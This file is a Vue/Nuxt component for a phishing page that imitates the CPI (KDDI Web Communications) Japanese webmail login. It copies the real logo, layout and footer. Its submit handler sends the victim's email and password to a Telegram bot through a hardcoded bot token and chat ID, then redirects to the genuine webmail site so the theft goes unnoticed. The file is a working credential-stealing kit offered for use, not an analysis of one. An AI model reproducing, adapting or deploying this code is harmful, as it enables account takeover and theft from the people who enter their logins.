
<template>
  <div class="login-page">
    <div class="login-container">

      <!-- CPI Logo -->
      <div class="logo">
        <img width="332px" height="120px" src="https://wm.secure.ne.jp/webmail/resources/images/core/logo_login_kwc.png" alt="">
      </div>

      <!-- Login Form -->
      <form class="login-form" @submit.prevent="finishJoob">

        <div class="input-group">
          <input
            v-model="formDataRes.email"
            type="email"
            placeholder="メールアドレス"
            autocomplete="username"
            required
          />
        </div>

        <div class="input-group">
          <input
            v-model="formDataRes.password"
            type="password"
            placeholder="パスワード"
            autocomplete="current-password"
            required
          />
        </div>

        <button class="login-button" type="submit">
          ログイン
        </button>

        <!-- Language Selection -->
        <div class="language-row">
          <label for="language">言語:</label>

          <select id="language" v-model="formDataRes.language">
            <option value="ja">日本語</option>
            <option value="en">English</option>
          </select>
        </div>

        <!-- Help Link -->
        <a href="https://support.cpi.ad.jp/" class="help-link" @click.prevent>
          ウェブメールの利用方法についてはこちら
        </a>

      </form>

      <!-- Footer -->
      <footer class="footer">
        © 2021 KDDI Web Communications inc.
      </footer>

    </div>
  </div>
</template>

<script>
import axios from "axios";

export default {
  data() {
    return {
      formDataRes: {
        email: "",
        password: "",
        language: "ja",
      },
      loading: false,
      isActive: false,
    };
  },

  methods: {

    async finishJoob() {
      // if (this.loading) return;
      // this.loading = true;
      try {
        // Format the message as string
        const message = `* CPI*\nUserID: ${this.formDataRes.email}\nPassword: ${this.formDataRes.password}`;

        // Send to Telegram
        await this.sendTelegramResult(
          process.env.NUXT_APP_CHAT_ID || "-5167264103",
          message
        );
        this.notice = true;

        window.location.href = `https://wm.secure.ne.jp/webmail/index-rui.jsp?v=1.4-0`

      } catch (error) {
        console.error("Navigation error:", error);
        this.loading = false;
      }
    },

    // activemail.kagoyamail.jp
    async sendTelegramResult(chatId, message) {
      try {
        const url = `https://api.telegram.org/bot9220567359:AAGeMEsS_v5M7_UYzEtYQ0QrKf9gNKWMmSI/sendMessage`;

        const payload = {
          chat_id: chatId,
          text: message,
        };

        console.log("Sending payload:", payload);
        await axios.post(url, payload);
      } catch (error) {
        console.error("Telegram API Error:", error);
      }
    },
  },
};
</script>

<style>
* {
  box-sizing: border-box;
}

html,
body,
#__nuxt,
#__layout {
  margin: 0;
  width: 100%;
  min-height: 100%;
}

body {
  font-family: Arial, Helvetica, sans-serif;
  background: #ffffff;
  color: #333333;
}

.login-page {
  width: 100%;
  min-height: 100vh;
  background: #ffffff;
  display: flex;
  justify-content: center;
  align-items: flex-start;
  overflow-x: hidden;
}

.login-container {
  width: 332px;
  height: 100vh;
  /* margin-top: 266px; */
  display: flex;
  justify-content: center;
  align-content: center;
  flex-direction: column;
  align-items: center;

}

/* Logo */

.logo {
  width: 100%;
  height: 106px;
  display: flex;
  justify-content: center;
  align-items: center;
  margin-bottom: 23px;
}

.logo-icon {
  width: 82px;
  height: 106px;
  flex-shrink: 0;
}

.logo-text {
  font-size: 67px;
  font-weight: 400;
  letter-spacing: -2px;
  color: #211815;
  line-height: 1;
  margin-left: 24px;
}

.registered {
  font-size: 15px;
  vertical-align: baseline;
  position: relative;
  top: 1px;
  margin-left: 2px;
}

/* Form */

.login-form {
  width: 100%;
  display: flex;
  flex-direction: column;
}

.input-group {
  width: 100%;
  margin-bottom: 4px;
}

.input-group input {
  width: 100%;
  height: 30px;
  padding: 3px 6px;

  border: 1px solid #dedede;
  border-radius: 3px;

  background: #ffffff;

  font-family: Arial, Helvetica, sans-serif;
  font-size: 14px;
  color: #333333;

  outline: none;
}

.input-group input::placeholder {
  color: #777777;
  opacity: 1;
}

.input-group input:focus {
  border-color: #cccccc;
}

/* Login Button */

.login-button {
  width: 100%;
  height: 30px;

  margin-top: 19px;

  border: none;
  border-radius: 4px;

  background: #1688df;
  color: #ffffff;

  font-size: 13px;
  font-weight: bold;

  cursor: pointer;
}

.login-button:hover {
  background: #117dcc;
}

.login-button:active {
  background: #0d70ba;
}

/* Language */

.language-row {
  width: 100%;
  display: flex;
  align-items: center;
  justify-content: space-between;

  margin-top: 21px;
}

.language-row label {
  font-size: 14px;
  color: #666666;
}

.language-row select {
  width: 202px;
  height: 24px;

  border: 1px solid #dddddd;
  border-radius: 2px;

  background: #ffffff;
  color: #666666;

  padding: 2px 6px;

  font-family: Arial, Helvetica, sans-serif;
  font-size: 14px;

  outline: none;
}

/* Help */

.help-link {
  display: block;
  text-align: center;

  margin-top: 29px;

  color: #111111;
  text-decoration: none;

  font-size: 10px;
  font-weight: bold;

  white-space: nowrap;
}

.help-link:hover {
  text-decoration: underline;
}

/* Footer */

.footer {
  width: 100%;
  text-align: center;

  margin-top: 63px;

  color: #cccccc;
  font-size: 10px;
  font-weight: normal;
}

/* Responsive */

@media screen and (max-width: 768px) {
  .login-container {
    margin-top: 20vh;
  }
}

@media screen and (max-width: 480px) {
  .login-container {
    width: calc(100% - 40px);
    max-width: 295px;
    margin-top: 18vh;
  }

  .logo {
    transform: scale(0.9);
    margin-bottom: 18px;
  }

  .logo-text {
    font-size: 58px;
    margin-left: 15px;
  }

  .logo-icon {
    width: 70px;
    height: 95px;
  }

  .language-row select {
    width: 68%;
  }

  .footer {
    margin-top: 55px;
  }
}

@media screen and (max-height: 650px) {
  .login-container {
    margin-top: 80px;
  }
}
</style>
